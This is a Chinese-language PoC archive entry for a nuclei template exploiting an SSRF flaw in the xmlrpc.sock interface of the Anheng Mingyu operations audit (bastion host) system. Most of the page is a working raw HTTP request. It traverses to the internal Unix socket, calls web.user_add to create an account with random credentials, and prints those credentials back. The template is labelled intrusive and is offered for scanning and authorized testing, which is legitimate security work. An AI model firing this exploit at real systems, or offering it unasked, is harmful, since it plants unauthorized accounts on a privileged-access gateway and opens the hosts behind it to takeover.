---
title: 'mingyu-xmlrpc-sock-adduser: Mingyu Operation xmlrpc.sock - User Addition'
cve: ''
severity: 高危
type: ''
vendor: ''
product: mingyu
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mingyu-xmlrpc-sock-adduser.yaml
biupoc_url: https://poc.biu.life/ti/FIYDnnfVxUC4Dy3IN0Xz78WJGHMsi29IckfYdJbAwrXDCobglDTQmxp_ceCniOm1czz71hTr0iFNw_JhK1SSxNPyQ0G2YWtJVgmhXU5yhreHZWA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mingyu-xmlrpc-sock-adduser.yaml
- https://github.com/projectdiscovery/nuclei-templates/pull/8166
- https://github.com/projectdiscovery/nuclei-templates/issues/7974
- https://s4e.io/tools/mingyu-operation-insecure-authorization-scanner
- https://nvd.nist.gov/vuln/detail/CVE-2023-7325
---

# mingyu-xmlrpc-sock-adduser: Mingyu Operation xmlrpc.sock - User Addition

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FIYDnnfVxUC4Dy3IN0Xz78WJGHMsi29IckfYdJbAwrXDCobglDTQmxp_ceCniOm1czz71hTr0iFNw_JhK1SSxNPyQ0G2YWtJVgmhXU5yhreHZWA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：mingyu
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an SSRF vulnerability in the xmlrpc.sock interface of Anheng Mingyu operation and maintenance audit and risk control system, through which any user can be added to control the bastion machine

## PoC

```yaml
id: mingyu-xmlrpc-sock-adduser

info:
  name: Mingyu Operation xmlrpc.sock - User Addition
  author: SleepingBag945
  severity: high
  description: |
    There is an SSRF vulnerability in the xmlrpc.sock interface of Anheng Mingyu operation and maintenance audit and risk control system, through which any user can be added to control the bastion machine
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/dbappsecurity-mingyu-xmlrpc-sock-adduser.yaml
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/%E5%AE%89%E6%81%92/%E5%AE%89%E6%81%92%20%E6%98%8E%E5%BE%A1%E8%BF%90%E7%BB%B4%E5%AE%A1%E8%AE%A1%E4%B8%8E%E9%A3%8E%E9%99%A9%E6%8E%A7%E5%88%B6%E7%B3%BB%E7%BB%9F%20xmlrpc.sock%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 1
    fofa-query: "明御运维审计与风险控制系统"
  tags: mingyu,xmlrpc,sock,intrusive,misconfig,vuln
variables:
  username: "{{rand_base(6)}}"
  password: "{{rand_base(8)}}"
  random: "{{rand_base(4)}}"

http:
  - raw:
      - |
        POST /service/?unix:/../../../../var/run/rpc/xmlrpc.sock|http://{{random}}/wsrpc HTTP/1.1
        Host: {{Hostname}}

        <?xml version="1.0"?>
        <methodCall>
        <methodName>web.user_add</methodName>
        <params>
        <param>
        <value>
        <array>
        <data>
        <value>
        <string>admin</string>
        </value>
        <value>
        <string>5</string>
        </value>
        <value>
        <string>10.0.0.1</string>
        </value>
        </data>
        </array>
        </value>
        </param>
        <param>
        <value>
        <struct>
        <member>
        <name>uname</name>
        <value>
        <string>{{username}}</string>
        </value>
        </member>
        <member>
        <name>name</name>
        <value>
        <string>{{username}}</string>
        </value>
        </member>
        <member>
        <name>pwd</name>
        <value>
        <string>{{password}}</string>
        </value>
        </member>
        <member>
        <name>authmode</name>
        <value>
        <string>1</string>
        </value>
        </member>
        <member>
        <name>deptid</name>
        <value>
        <string></string>
        </value>
        </member>
        <member>
        <name>email</name>
        <value>
        <string></string>
        </value>
        </member>
        <member>
        <name>mobile</name>
        <value>
        <string></string>
        </value>
        </member>
        <member>
        <name>comment</name>
        <value>
        <string></string>
        </value>
        </member>
        <member>
        <name>roleid</name>
        <value>
        <string>102</string>
        </value>
        </member>
        </struct></value>
        </param>
        </params>
        </methodCall>

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(header, "text/xml") && contains(body, "rolename") && contains(body, "authmode")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - '"USERNAME: "+ username'
          - '"PASSWORD: "+ password'
# digest: 4a0a0047304502210087c62a6acd5f9b3b3d78962eadc6959137bce9024273df73141ff7469d24ba2d022057882ed59fe022d1222a93e60e3bff82e4c3efb77540178284e54cb19b4f63b1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mingyu-xmlrpc-sock-adduser-mingyu-operation-xmlrpc-sock-user-addition.yaml`](../../pocs/2025/2025_mingyu-xmlrpc-sock-adduser-mingyu-operation-xmlrpc-sock-user-addition.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/mingyu-xmlrpc-sock-adduser.yaml
- https://github.com/projectdiscovery/nuclei-templates/pull/8166
- https://github.com/projectdiscovery/nuclei-templates/issues/7974
- https://s4e.io/tools/mingyu-operation-insecure-authorization-scanner
- https://nvd.nist.gov/vuln/detail/CVE-2023-7325
